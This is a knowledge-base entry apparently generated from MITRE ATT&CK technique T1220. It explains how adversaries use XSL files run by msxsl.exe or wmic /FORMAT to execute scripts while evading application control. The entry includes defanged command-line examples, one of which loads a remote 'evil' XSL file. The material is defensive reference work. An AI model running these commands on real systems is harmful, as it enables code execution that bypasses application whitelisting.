---
title: "XSL Script Processing"
mitre_id: "T1220"
type: "technique"
stix_id: "attack-pattern--ebbe170d-aa74-4946-8511-9921243415a3"
created: "2018-10-17T00:14:20.652Z"
modified: "2026-04-15T22:53:58.559Z"
version: "2.0"
domains:
  - "enterprise-attack"
contributors:
  - "Avneet Singh"
  - "Casey Smith"
  - "Praetorian"
source: "MITRE ATT&CK Enterprise"
source_url: "https://raw.githubusercontent.com/mitre-attack/attack-stix-data/master/enterprise-attack/enterprise-attack.json"
mitre_url: "https://attack.mitre.org/techniques/T1220"
generated_by: "attackstack build.py"
tags:
  - "mitre/attack"
  - "mitre/technique"
  - "os/windows"
  - "tactic/stealth"
is_subtechnique: false
parent_technique: ""
tactics:
  - "TA0005"
platforms:
  - "Windows"
data_sources: []
data_components: []
tools: []
---

Adversaries may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages. (Citation: Microsoft XSLT Script Mar 2017)

Adversaries may abuse this functionality to execute arbitrary files while potentially bypassing application control. Similar to [Trusted Developer Utilities Proxy Execution](https://attack.mitre.org/techniques/T1127), the Microsoft common line transformation utility binary (msxsl.exe) (Citation: Microsoft msxsl.exe) can be installed and used to execute malicious JavaScript embedded within local or remote (URL referenced) XSL files. (Citation: Penetration Testing Lab MSXSL July 2017) Since msxsl.exe is not installed by default, an adversary will likely need to package it with dropped files. (Citation: Reaqta MSXSL Spearphishing MAR 2018) Msxsl.exe takes two main arguments, an XML source file and an XSL stylesheet. Since the XSL file is valid XML, the adversary may call the same XSL file twice. When using msxsl.exe adversaries may also give the XML/XSL files an arbitrary file extension.(Citation: XSL Bypass Mar 2019)

Command-line examples:(Citation: Penetration Testing Lab MSXSL July 2017)(Citation: XSL Bypass Mar 2019)

* <code>msxsl.exe customers[.]xml script[.]xsl</code>
* <code>msxsl.exe script[.]xsl script[.]xsl</code>
* <code>msxsl.exe script[.]jpeg script[.]jpeg</code>

Another variation of this technique, dubbed “Squiblytwo”, involves using [Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047) to invoke JScript or VBScript within an XSL file.(Citation: LOLBAS Wmic) This technique can also execute local/remote scripts and, similar to its [Regsvr32](https://attack.mitre.org/techniques/T1218/010)/ "Squiblydoo" counterpart, leverages a trusted, built-in Windows tool. Adversaries may abuse any alias in [Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047) provided they utilize the /FORMAT switch.(Citation: XSL Bypass Mar 2019)

Command-line examples:(Citation: XSL Bypass Mar 2019)(Citation: LOLBAS Wmic)

* Local File: <code>wmic process list /FORMAT:evil[.]xsl</code>
* Remote File: <code>wmic os get /FORMAT:”https[:]//example[.]com/evil[.]xsl”</code>

**Tactics:** [[kb/mitre/tactics/TA0005-stealth|TA0005 Stealth]]  
**Technique:** [[kb/mitre/techniques/T1220-xsl-script-processing|T1220 XSL Script Processing]]

- [[ws/mitre/techniques/T1220-xsl-script-processing-note|Note does not exist, click to create]]

## Tools

None.

## Detection

No MITRE detection guidance provided.

## Data Components

None.

## References

- [mitre-attack T1220](https://attack.mitre.org/techniques/T1220)
- [Reaqta MSXSL Spearphishing MAR 2018](https://reaqta.com/2018/03/spear-phishing-campaign-leveraging-msxsl/)
- [LOLBAS Wmic](https://lolbas-project.github.io/lolbas/Binaries/Wmic/)
- [Microsoft msxsl.exe](https://web.archive.org/web/20190508171106/https://www.microsoft.com/en-us/download/details.aspx?id=21714)
- [Penetration Testing Lab MSXSL July 2017](https://pentestlab.blog/2017/07/06/applocker-bypass-msxsl/)
- [XSL Bypass Mar 2019](https://medium.com/@threathuntingteam/msxsl-exe-and-wmic-exe-a-way-to-proxy-code-execution-8d524f642b75)
- [Microsoft XSLT Script Mar 2017](https://docs.microsoft.com/dotnet/standard/data/xml/xslt-stylesheet-scripting-using-msxsl-script)
